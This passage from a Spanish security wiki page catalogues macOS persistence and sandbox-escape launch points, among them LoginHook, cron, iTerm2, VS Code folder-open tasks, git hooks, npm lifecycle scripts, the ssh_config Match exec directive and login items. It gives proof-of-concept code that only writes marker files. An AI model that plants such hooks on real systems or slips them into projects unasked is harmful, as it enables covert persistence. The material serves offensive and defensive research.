Están obsoletos, pero se pueden usar para ejecutar comandos cuando un usuario inicia sesión.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Esta configuración se almacena en `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Para eliminarla:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

La del usuario root se almacena en **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Elusión condicional del sandbox

> [!TIP]
> Aquí puedes encontrar ubicaciones de inicio útiles para la **elusión del sandbox** , que permiten ejecutar algo simplemente **escribiéndolo en un archivo** y **esperando condiciones no muy comunes** , como **programas instalados, acciones de un usuario «poco común»** o entornos específicos.

### Cron

**Artículo**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Sin embargo, tienes que poder ejecutar el binario `crontab`
  - O ser root
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Ubicación

- **`/usr/lib/cron/tabs/`**
  - Se requiere root para el acceso de escritura directo. No se requiere root si puedes ejecutar `crontab <file>`
  - **Activador**: La programación del crontab instalado. `at` y `periodic` son mecanismos independientes que se describen a continuación.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Descripción y explotación

Lista los trabajos cron del **usuario actual** con:

```bash
crontab -l
```

El plist de launchd del demonio cron del sistema tiene una entrada `QueueDirectories` para `/usr/lib/cron/tabs`; ahí se guardan los crontabs de usuario instalados. Para inspeccionar los crontabs de otros usuarios se necesita acceso root:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

En una cuenta desechable, se puede instalar una entrada cron de usuario que solo escriba un marcador con `crontab` y eliminarla después de observarla. Ejecutar `crontab <file>` **reemplaza todo el crontab existente de la cuenta**, así que guárdalo y restáuralo si la cuenta no es desechable:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Análisis: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 solía tener permisos TCC concedidos

#### <span class="translation-source-anchor" id="locations-2"></span>Ubicaciones

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Activador**: Inicia iTerm2 con un script de la API de Python apto en esa carpeta
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Activador**: Inicia iTerm2; el enlace de inicio de AppleScript se documenta por separado
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Activador**: Crea una sesión con el perfil cuyo comando o texto inicial invoque la carga útil

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Descripción y explotación

La [guía actual de la API de Python de iTerm2](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) documenta scripts de **Python** de ejecución automática en `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. No establece que se ejecute un archivo `.sh` ejecutable cualquiera en esa carpeta. Para una cuenta desechable, guarda esto como `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

La [guía actual de AppleScript de iTerm2](https://iterm2.com/documentation-scripting.html) documenta por separado `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, con una ruta alternativa heredada `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` cuando la carpeta moderna no existe. Un AppleScript que solo escribe un marcador es:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Estos ejemplos de scripts se contrastaron con la documentación de iTerm2; no se ejecutaron en la sesión de escritorio activa. Después de probarlos en una cuenta desechable, elimina el script de prueba y `/tmp/ht-iterm-autolaunch-marker` o `/tmp/iterm2-autolaunchscpt`, respectivamente.

Las preferencias de iTerm2 ubicadas en **`~/Library/Preferences/com.googlecode.iterm2.plist`** pueden especificar un comando de perfil o un texto inicial. Este último se escribe en una sesión; su ejecución depende de que un shell lo interprete. La [documentación de perfiles de iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) describe el comando que se ejecuta al crear una sesión nueva con ese perfil.

Este ajuste se puede configurar en los ajustes de iTerm2:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Y el comando se refleja en las preferencias:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Para realizar una evaluación segura, inspecciona el perfil elegido en los ajustes de iTerm2 o lee una copia de su archivo de preferencias. Cambiar `Initial Text` en un perfil activo afectaría las sesiones de un usuario, así que no se modificó ninguna preferencia en el Mac de investigación.

### xbar

Informe: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Pero xbar debe estar instalado
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permisos de Accesibilidad

#### <span class="translation-source-anchor" id="location-8"></span>Ubicación

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Activación**: al ejecutarse xbar

#### <span class="translation-source-anchor" id="description-1"></span>Descripción

Si está instalado el popular programa [**xbar**](https://github.com/matryer/xbar), es posible escribir un script de shell en **`~/Library/Application\ Support/xbar/plugins/`** que se ejecutará al iniciar xbar:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Informe**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Pero Hammerspoon debe estar instalado
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permisos de Accesibilidad

#### <span class="translation-source-anchor" id="location-9"></span>Ubicación

- **`~/.hammerspoon/init.lua`**
  - **Activación**: al ejecutarse Hammerspoon

#### <span class="translation-source-anchor" id="description-2"></span>Descripción

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) funciona como plataforma de automatización para **macOS** y utiliza el **lenguaje de scripting LUA** para sus operaciones. Cabe destacar que admite la integración de código AppleScript completo y la ejecución de scripts de shell, lo que amplía considerablemente sus capacidades de scripting.<sup>[[13]](#references)</sup>

La aplicación busca un único archivo, `~/.hammerspoon/init.lua`, y, al iniciarse, ejecuta el script.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Útil para eludir el entorno aislado: [✅](https://emojipedia.org/check-mark-button)
  - Pero BetterTouchTool debe estar instalado
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permisos de Automatización-Atajos y Accesibilidad

#### <span class="translation-source-anchor" id="location-10"></span>Ubicación

- Un archivo de script **ya referenciado** por un ajuste preestablecido habilitado de BetterTouchTool, o la configuración de ese ajuste en `~/Library/Application Support/BetterTouchTool/`. La ruta exacta del script depende de cómo se haya configurado el ajuste.

[La referencia de acciones de BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) documenta las acciones de scripts de shell y comandos en segundo plano. El evento de teclado, ratón, panel táctil, widget u otro configurado debe producirse mientras el ajuste preestablecido correspondiente esté activo; [su guía de activadores](https://docs.folivora.ai/docs/configuration/new-trigger/) muestra esta asociación. Un archivo aleatorio en el directorio de soporte de aplicaciones no es un activador. Una acción ya configurada que carga un script externo con permisos de escritura es un objetivo más acotado para pasar de escritura a ejecución. El código se ejecuta con la cuenta del usuario de BetterTouchTool, sujeto a los permisos reales concedidos por macOS. BetterTouchTool no estaba en `/Applications` en el Mac de investigación, por lo que no se modificó ni ejecutó ningún ajuste preestablecido localmente.

### Alfred

- Útil para eludir el entorno aislado: [✅](https://emojipedia.org/check-mark-button)
  - Pero Alfred debe estar instalado
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Solicita permisos de Automatización, Accesibilidad e incluso de acceso completo al disco

#### <span class="translation-source-anchor" id="location-11"></span>Ubicación

- Un script o archivo **ya referenciado** por un flujo de trabajo de Alfred instalado, o ese flujo dentro del directorio `Alfred.alfredpreferences` configurado por el usuario. El directorio de preferencias puede sincronizarse y no tiene una ruta universal fija.

[La guía de flujos de trabajo de Alfred](https://www.alfredapp.com/help/workflows/) describe el requisito de Powerpack y la instalación mediante su interfaz. Debe activarse la tecla de acceso rápido, la palabra clave u otro activador configurado de un flujo de trabajo instalado; [el ejemplo de tecla de acceso rápido de Alfred](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) muestra una acción de script. [La referencia del entorno de Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) expone la ruta de preferencias seleccionada como `alfred_preferences`. Soltar un archivo de flujo de trabajo no registrado en un directorio cualquiera no demuestra que vaya a instalarse o ejecutarse. El código se ejecuta como el usuario de Alfred con la sesión iniciada y con sus permisos reales de macOS. Alfred no estaba en `/Applications` en el Mac de investigación, así que esta ruta se evaluó únicamente a partir de la documentación.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Comandos de script de Raycast y actualización de extensiones

- **Destino de escritura:** un script ejecutable en un directorio **ya añadido** en Ajustes de Raycast → Comandos de script. Raycast no analiza directorios nuevos creados arbitrariamente. La [guía de Comandos de script de Raycast](https://manual.raycast.com/script-commands) explica cómo registrar directorios.
- **Activación e identidad:** el usuario invoca el comando indexado, lo invoca una tecla de acceso rápido configurada o un mecanismo alternativo, o Raycast actualiza un script `inline` según su `@raycast.refreshTime` configurado. El script se ejecuta mediante su intérprete como el usuario de Raycast con la sesión iniciada. La [referencia de metadatos original](https://github.com/raycast/script-commands#metadata) limita la actualización automática a los comandos integrados, y el [manifiesto de extensiones de Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) admite por separado un `interval` para los comandos de extensiones instaladas de `no-view` o `menu-bar`. Añadir simplemente un comando de script normal no lo programa para ejecutarse.

Para una cuenta desechable con un directorio de scripts registrado, el script integrado que solo crea un marcador es:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Guárdalo en el directorio registrado, haz que sea ejecutable y deja que Raycast lo actualice. Después, elimina ese archivo y `/tmp/ht-raycast-refresh-marker`. Raycast no aparecía con su nombre habitual `/Applications` en el Mac de investigación, así que esto se basa en la documentación y no se ejecutó localmente. Los permisos de Accesibilidad, Automatización y acceso a archivos siguen sujetos a las solicitudes de permisos de macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Tareas automáticas de espacio de trabajo de Visual Studio Code

- **Destino de escritura:** `.vscode/tasks.json` dentro de un espacio de trabajo que abrirá el usuario.
- **Activación:** abrir ese espacio de trabajo en VS Code, pero solo si la carpeta es de confianza **y** se han permitido las tareas automáticas. Un espacio de trabajo que no sea de confianza nunca ejecuta tareas automáticas; la configuración predeterminada solicita confirmación al usuario antes de la primera ejecución automática. La [documentación de tareas de VS Code](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) y la [documentación sobre la confianza en los espacios de trabajo](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) describen ambas condiciones.
- **Identidad de ejecución:** la cuenta del usuario de VS Code, mediante el proceso configurado para la tarea. Esta ejecución es específica de la aplicación, no persistencia al iniciar sesión.

En un **espacio de trabajo nuevo y desechable**, coloca esta tarea que solo crea un marcador en `.vscode/tasks.json`:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Tras abrir el espacio de trabajo de confianza y permitir las tareas automáticas, comprueba si existe `.autostart-task-ran`. Elimina la entrada de la tarea y el marcador para limpiar todo. **Esto se verificó con la documentación de Microsoft y el paquete instalado de VS Code 1.139.1; no se ejecutó en la sesión de escritorio activa.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Hosts de mensajería nativa de Chrome

- **Destino de escritura:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` para el usuario actual o `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` para todos los usuarios (se requiere escritura de administrador). Chromium y Chrome for Testing usan directorios diferentes; consulta [la tabla de rutas actuales de Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Desencadenante:** Una extensión de Chrome instalada con el permiso `nativeMessaging` llama a `chrome.runtime.connectNative()` o `chrome.runtime.sendNativeMessage()` usando el nombre exacto del host indicado en el manifiesto. Chrome inicia entonces el ejecutable del host. Abrir Chrome por sí solo no ejecuta un nuevo host nativo arbitrario; crear un manifiesto sin una extensión que lo invoque no hace nada. [La guía de mensajería nativa de Chrome](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) documenta este protocolo.
- **Identidad de ejecución:** La cuenta del usuario de Chrome. El manifiesto debe indicar una ruta absoluta al ejecutable y autorizar explícitamente el origen de la extensión que lo invoca.

En una cuenta de navegador desechable con una extensión de prueba, el siguiente par de archivos demuestra el vínculo entre escritura y ejecución. El nombre del archivo del manifiesto debe coincidir con su `name`, y se debe sustituir `TEST_EXTENSION_ID` por el ID real de esa extensión:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Guarda este JSON como `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. El ejecutable que solo crea un marcador, en la ruta indicada por `path` del manifiesto, puede contener:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Cuando la extensión de prueba llame a `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` desde su trabajador de servicio o página de extensión, el marcador demostrará que se inició el host. Este host mínimo no implementa el protocolo de respuesta de Chrome con prefijo de longitud, por lo que la extensión podría informar de un error de mensajería después de escribir el marcador. Elimina el manifiesto de prueba, el host y el marcador para limpiar. En macOS 26.5.2 estaban presentes la app de Chrome y ambos directorios de manifiestos; **el perfil activo de Chrome no se modificó ni se utilizó**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Comandos de eventos de teclas de Karabiner-Elements

- **Destino de escritura:** `~/.config/karabiner/karabiner.json` en una cuenta donde Karabiner-Elements esté instalado y en ejecución. [La guía de ubicación de archivos de Karabiner](https://karabiner-elements.pqrs.org/docs/json/location/) indica que la app observa y vuelve a cargar este archivo después de una escritura. Los archivos JSON de `assets/complex_modifications` son únicamente ajustes preestablecidos que se pueden importar; escribir uno ahí no activa una regla.
- **Desencadenante:** El evento de tecla configurado una vez que la regla está activa. La [referencia de `to.shell_command`](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) documenta la ejecución de comandos. Esto no ejecuta código al iniciar sesión ni cada vez que se escribe un archivo.
- **Identidad de ejecución:** El usuario que inició sesión y ejecuta el proceso de usuario de Karabiner. Los permisos propios de la app y cualquier acceso de TCC dependen de la app y de la versión.

En una cuenta de prueba desechable, añade este objeto de regla a la matriz `complex_modifications.rules` del perfil seleccionado en `karabiner.json`, conservando el resto del perfil. Pulsa F18 para crear un marcador inocuo y luego elimina esta regla y el marcador. Elegir F18 evita sustituir una tecla de escritura habitual:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements no estaba instalado en `/Applications` en el equipo de prueba con macOS 26.5.2, así que esto es una prueba de concepto respaldada por documentación, no un resultado de ejecución local.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Hooks de Git en un repositorio local

- **Destino de escritura:** Un hook ejecutable como `<repo>/.git/hooks/post-checkout`. Si `core.hooksPath` ya está configurado, usa en su lugar ese directorio. Un hook confirmado en el repositorio como archivo fuente normal con seguimiento no se instala automáticamente en un clon.
- **Desencadenante:** La operación de Git correspondiente. Por ejemplo, `post-checkout` se ejecuta después de `git checkout` o `git switch`, y también puede ejecutarse después de clonar o crear un árbol de trabajo. [La referencia de hooks de Git](https://git-scm.com/docs/githooks) enumera los eventos y el requisito del bit ejecutable; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) cambia el directorio de búsqueda.
- **Identidad de ejecución:** La cuenta que ejecuta Git. El hook solo puede ejecutarse si el actor tiene permisos de escritura en el directorio de hooks efectivo del repositorio y el usuario realiza después la operación de Git correspondiente.

Esta prueba de concepto, que solo crea un marcador, crea un repositorio totalmente desechable, instala un hook y cambia de rama. Se ejecutó correctamente con Apple Git 2.50.1 en macOS 26.5.2:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>Scripts del ciclo de vida de npm en un proyecto

- **Destino de escritura:** El mapa `scripts` del `package.json` de un proyecto en el que se pueda escribir, o de un paquete de dependencia instalado cuyo script de ciclo de vida ejecutará el usuario. Es un gancho del flujo de trabajo de desarrollo, no se ejecuta al abrir un directorio.
- **Activación e identidad:** Una operación posterior de `npm install` o `npm ci` con los scripts de ciclo de vida permitidos ejecuta `preinstall`, `install` y `postinstall` con la identidad del usuario que ejecuta npm. Un `npm run <name>` normal también ejecuta los scripts `pre<name>` y `post<name>` correspondientes. [La referencia de ciclo de vida de npm](https://docs.npmjs.com/cli/v11/using-npm/scripts) enumera los eventos; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) puede suprimir los scripts de ciclo de vida de instalación. La versión y la configuración de políticas pueden cambiar lo que se permite, así que comprueba la versión de npm de destino.

Esta PoC que solo escribe un marcador se ejecutó con npm local en un directorio vacío y desechable. No descarga dependencias ni modifica el proyecto del usuario:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Esto es distinto de los archivos de inicio del intérprete de Python: npm debe realizar la acción de instalación o ejecución pertinente, mientras que el código `site` de Python puede cargarse en una invocación normal del intérprete. De forma similar, los destinos genéricos de `Makefile` y las definiciones de tareas de compilación requieren que el usuario o una herramienta ya configurada invoque ese destino; no son rutas independientes de inicio automático del sistema operativo.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Configuración de inicio de Vim

- **Destino de escritura:** `~/.vimrc` del usuario que iniciará Vim (u otro archivo de inicio seleccionado según el orden de inicialización de Vim). [La referencia de inicio de Vim](https://vimhelp.org/starting.txt.html) documenta el archivo y las sobrescrituras `VIMINIT`/`EXINIT`.
- **Activación:** Un inicio normal posterior de Vim que cargue esta configuración. `-u NONE` de Vim omite el vimrc del usuario. Esta ejecución es específica del editor, no un desencadenante de inicio de sesión del sistema operativo.
- **Identidad de ejecución:** La cuenta del usuario de Vim.

La siguiente PoC aislada se ejecutó con `/usr/bin/vim` de macOS; no escribe preferencias reales de Vim ni documentos abiertos:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim tiene una ruta de configuración de usuario independiente, `$XDG_CONFIG_HOME/nvim/init.lua` o `init.vim`, y también carga scripts de sus directorios de ejecución `plugin/` según su [documentación de inicio](https://neovim.io/doc/user/starting/). Neovim no estaba instalado en la máquina de prueba con macOS 26.5.2, así que esta variante no se ejecutó allí.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>Comandos de configuración del cliente SSH

- **Destino de escritura:** `~/.ssh/config`, u otro archivo que ya incluya. Este es un archivo de configuración del **cliente** ; es independiente del `~/.ssh/rc` del lado del servidor que se describe más abajo.
- **Activación:** Una invocación de `ssh` que coincida. `Match exec` ejecuta un comando local mientras el cliente evalúa su configuración, incluso con `ssh -G`, que muestra la configuración sin conectarse. `ProxyCommand` se ejecuta cuando el cliente establece una conexión coincidente. `LocalCommand` se ejecuta solo después de una conexión satisfactoria y requiere `PermitLocalCommand yes` (el valor predeterminado es `no`). Estos tienen tiempos de ejecución y requisitos previos distintos; escribirlos por sí solo no los ejecuta. Consulta la documentación oficial de [OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Identidad de ejecución:** El usuario local que ejecuta `ssh`. Se necesitan un host coincidente, un archivo de configuración aplicable y cualquier conexión requerida. `ssh -F` permite seleccionar otro archivo de configuración.

Esta PoC que solo escribe un marcador se ejecutó con el cliente SSH de Apple en macOS 26.5.2. `-G` prueba `Match exec` sin establecer una conexión de red ni leer la configuración SSH real del usuario:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Archivos de inicialización del depurador

- **Escribe el destino:** `~/.lldbinit` o el archivo específico de la aplicación con mayor prioridad, como `~/.lldbinit-lldb`. LLDB lee uno al iniciarse el depurador. De forma predeterminada, un `.lldbinit` del directorio actual **no** se ejecuta; el usuario debe habilitar `target.load-cwd-lldbinit` o pasar `--local-lldbinit`. Consulta el [manual de LLDB](https://lldb.llvm.org/man/lldb.html).
- **Activación e identidad:** El usuario inicia LLDB sin `--no-lldbinit`; los comandos se ejecutan como ese usuario. El simple hecho de abrir un proyecto no implica que se ejecute el `.lldbinit` del proyecto.

La siguiente prueba, que solo emplea marcadores, se ejecutó en LLDB en macOS 26.5.2, con un directorio de inicio y un directorio de trabajo aislados:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

Para **GDB**, la [documentación de inicio del proyecto](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) enumera `$HOME/Library/Preferences/gdb/gdbinit` y luego `~/.gdbinit` en macOS. Un `.gdbinit` del directorio actual está sujeto a la [ruta segura de carga automática](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), y `-nx`/`-nh` suprimen los archivos de inicialización. GDB no estaba instalado en el Mac de prueba, así que esta variante no se ejecutó localmente.

### SSHRC

Análisis: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Útil para eludir el entorno aislado: [✅](https://emojipedia.org/check-mark-button)
  - Pero es necesario habilitar y usar ssh
- Elusión de TCC: [✅](https://emojipedia.org/check-mark-button)
  - Uso de SSH para obtener acceso completo al disco

#### <span class="translation-source-anchor" id="location-12"></span>Ubicación

- **`~/.ssh/rc`**
  - **Activación**: Inicio de sesión mediante ssh
- **`/etc/ssh/sshrc`**
  - Se requieren privilegios de root
  - **Activación**: Inicio de sesión mediante ssh

> [!CAUTION]
> Para activar ssh se requiere acceso completo al disco:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Descripción y explotación

De forma predeterminada, salvo que se configure `PermitUserRC no` en `/etc/ssh/sshd_config`, cuando un usuario **inicia sesión mediante SSH** , se ejecutan los scripts **`/etc/ssh/sshrc`** y **`~/.ssh/rc`** se ejecutarán.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Elementos de inicio de sesión**

Análisis: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Útil para eludir el sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Pero debes ejecutar `osascript` con argumentos
- Elusión de TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Ubicaciones

- **Aplicación auxiliar registrada como elemento de inicio de sesión:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (ubicación habitual dentro del paquete).
  - **Activación:** El registro puede iniciar la aplicación auxiliar de inmediato; después se inicia en los siguientes inicios de sesión del usuario, sujeto a aprobación.
- **Agente/daemon registrado dentro del paquete:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` o `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Activación:** Un agente aprobado puede iniciarse al registrarse y en los siguientes inicios de sesión; un daemon aprobado se inicia al arrancar el sistema. Un daemon requiere aprobación de administrador.

#### <span class="translation-source-anchor" id="description-3"></span>Descripción

En **Ajustes del Sistema → General → Ítems de inicio y extensiones**, los usuarios pueden revisar los elementos de inicio y en segundo plano. macOS 13 y versiones posteriores ofrecen [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) para registrar elementos de inicio, agentes de lanzamiento y daemons incluidos en un paquete. Su [comportamiento de `register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) varía según el tipo y el estado de aprobación. **Escribir una aplicación auxiliar en un paquete de app no basta para registrar un elemento de inicio nuevo.** Por el contrario, si se puede escribir en el ejecutable de una aplicación auxiliar ya registrada, modificarlo puede afectar a su siguiente ejecución sin necesidad de volver a registrarlo; primero verifica la ruta real y las comprobaciones de firma de código.

A continuación se muestra una forma de solo lectura de buscar aplicaciones auxiliares incluidas en un Mac; no registra ni inicia ninguna:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Para un plist de lanzamiento incluido en un paquete, resuelve `BundleProgram` **en relación con la raíz del paquete de la app** (por ejemplo, `Contents/MacOS/Helper`), tal como especifica [la guía de migración de Apple para Service Management](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos). Un inventario de solo lectura de `/Applications` en el Mac de investigación encontró 14 entradas de aplicaciones auxiliares incluidas en paquetes y cinco declaraciones de `BundleProgram`; se resolvieron los cinco destinos y dos superaron una comprobación de escritura por parte del usuario. Esa comprobación **no** demuestra que ninguna de las dos aplicaciones auxiliares esté registrada, habilitada, pueda ejecutarse tras la validación de firma o sea accesible desde un sandbox. `sfltool dumpbtm` mostró 150 registros con nombre en este Mac; es una herramienta de inspección, no una prueba de que todos los registros estén en ejecución.

Los elementos de inicio antiguos también pueden gestionarse mediante eventos de Apple. Es posible enumerarlos, añadirlos y eliminarlos desde la línea de comandos, aunque añadirlos modifica la configuración persistente de inicio de sesión del usuario y puede requerir la aprobación de Automatización:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
